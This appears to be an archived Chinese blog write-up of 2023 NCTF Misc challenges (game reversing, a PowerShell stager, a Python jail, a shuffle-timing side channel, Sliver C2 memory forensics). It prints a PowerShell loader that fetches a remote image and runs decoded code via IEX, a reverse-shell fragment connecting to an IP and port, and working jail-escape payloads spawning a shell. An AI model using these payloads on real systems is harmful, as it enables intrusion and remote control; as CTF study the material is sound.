---
title: 2023 NCTF Writeup
author: nvme0n1p
blog_name: 溴化锂的笔记本
blog_url: https://nvme0n1p.dev/
source_url: https://nvme0n1p.dev/posts/2023-nctf-wp
published_at: '2024-02-07'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- 技术
- 题解
summary: 为什么只有Misc呢？当时有没有开其他方向（躺
license: 版权归原作者所有
content_hash: sha256:26521b876a74df5b1e3ff9e38b5d60021b592f6e60eaa72c2bcc2cf34617db4f
---

> **原文标题**：2023 NCTF Writeup
> **作者 / 博客**：nvme0n1p（[溴化锂的笔记本](https://nvme0n1p.dev/)）
> **原文链接**：<https://nvme0n1p.dev/posts/2023-nctf-wp>
> **发布日期**：2024-02-07 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### Misc

后面三个题是赛后做出来的。

#### 1.Jump For Signin

方法1是跳一下。

方法2是用dnSpy打开_Data/Managed下的Assembly-CSharp.dll，在CubeGenerator类中能找到方块坐标。

复制出来写个脚本即可得到图片和答案。

#### 2.Jump For Flag

同上一题方法二

```python
r = [(...)]
from PIL import Image
img = Image.new("RGB", (32, 32))
for s in r:
img.putpixel((s[0], s[2]), s[3] == 1 and (255, 255, 255) or (0, 0, 0))
img.save("6.png")

```

#### 3.NCTF2077:jackpot

一个.net的exe（主办方挺喜欢用.NET啊

打开找到3.ps1

```powershell
$flag = "-873e-12a9595bbce8}";
sal a New-Object;
Add-Type -A System.Drawing;
$g = a System.Drawing.Bitmap((a Net.WebClient).OpenRead("https://zysgmzb.club/hello/nctf.png"));
$o = a Byte[] 36600;
(0..14) | % { foreach ($x in(0..2439)) {
    $p = $g.GetPixel($x, $_);
    $o[$_ * 2440 + $x] = ([math]::Floor(($p.B-band15) * 16)-bor($p.G -band 15))
    }
};
IEX([System.Text.Encoding]::ASCII.GetString($o[0..35134]))

```

多次解密后是

```powershell
$socket = new-object System.Net.Sockets.TcpClient('192.168.207.1', 2333);
if ($socket -eq $null) { exit 1 }
$stream = $socket.GetStream();
$writer = new-object System.IO.StreamWriter($stream);
$buffer = new-object System.Byte[] 1024;
$encoding = new-object System.Text.AsciiEncoding;
$ffllaagg = "NCTF{5945cf0b-fdd6-4b7b";
...
```

拼接即可

#### 4.ezjail

白名单里只有`abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+=#`几个字符，果断退出

回头找了找发现是utf-7编码。且python可以识别这样的东西：`#encoding=utf7...`

但是问题是网上找到的utf-7样子是...`+AAA-`的形式，那不就无解了？

去找了找python源代码发现可以不用分隔符....直接流的模式也行

```python
payload = """
import os
os.system("sh")
"""

import base64 as b64

def utf7_encode(s):
    return "+" + b64.b64encode(s.encode("utf-16-be")).decode()[:-2]

payload = f"#coding=utf7{utf7_encode(payload)}"
print(payload)
from pwn import remote

r = remote("124.220.8.243", 9999)
r.sendline("E")
print(r.recv(4096).decode())
r.sendline(payload)
r.interactive()
```

```bash
$ ls
flag_390FEB17FDECBF7C98424D58D226D0199B7FAF574FE740C140EEED87F4D18F1D
server.py
$ cat fla*
NCTF{82e7f7a2-154d-4d20-baa1-d8555fc1077a}
```

#### 5.randommaker

看代码知道将输入随机排列后运行。

加上中间一个1e4次的判断。知道是侧信道攻击来爆破时间戳。

使用二分法加快速度。

代码如下

```powershell
from pwn import *
from random import Random
import time

# context.log_level = "debug"

timestamp = int(time.time() * 1000)

r_map = {i: Random(i) for i in range(timestamp - 2000, timestamp + 2000)}
p = connect("124.220.8.243", 1337)

for i in range(100):
    p.sendlineafter(b">>> ", b"12")
    result = b"-" in p.recvuntil(b"of")
    blist = []
    for k, v in r_map.items():
        tmp = list("12")
        v.shuffle(tmp)
        if result and tmp == ["1", "2"]:
            continue
        elif not result and tmp == ["2", "1"]:
            continue
        else:
            blist.append(k)
    for k in blist:
        r_map.pop(k)
    if len(r_map) == 1:
        print(r_map)
        print(i)
        break

random, *_ = r_map.values()
payload = "__import__('os').system('cat fla*')"
l = [i for i in range(len(payload))]
random.shuffle(l)

payloadfi = ["?" for _ in range(len(payload))]
for i in range(len(payload)):
    payloadfi[l[i]] = payload[i]

true_payload = "".join(payloadfi)
p.sendline(true_payload.encode())
p.interactive()
```

#### 6.NCTF2077:slivery

内存取证+浏览分析。

内存镜像里找可以找到桌面上的`flag.zip`，还有和题目相关的`slivery.exe`

查询可知`sliverc2`是一个加密流量的恶意程序。

用工具<https://github.com/Immersive-Labs-Sec/SliverC2-Forensics>分析流量包。

取出exe的dump可以获取session，然后全部解析。

命令中可以找到password`P@33w000000rd_U_GOT`解压得到flag。
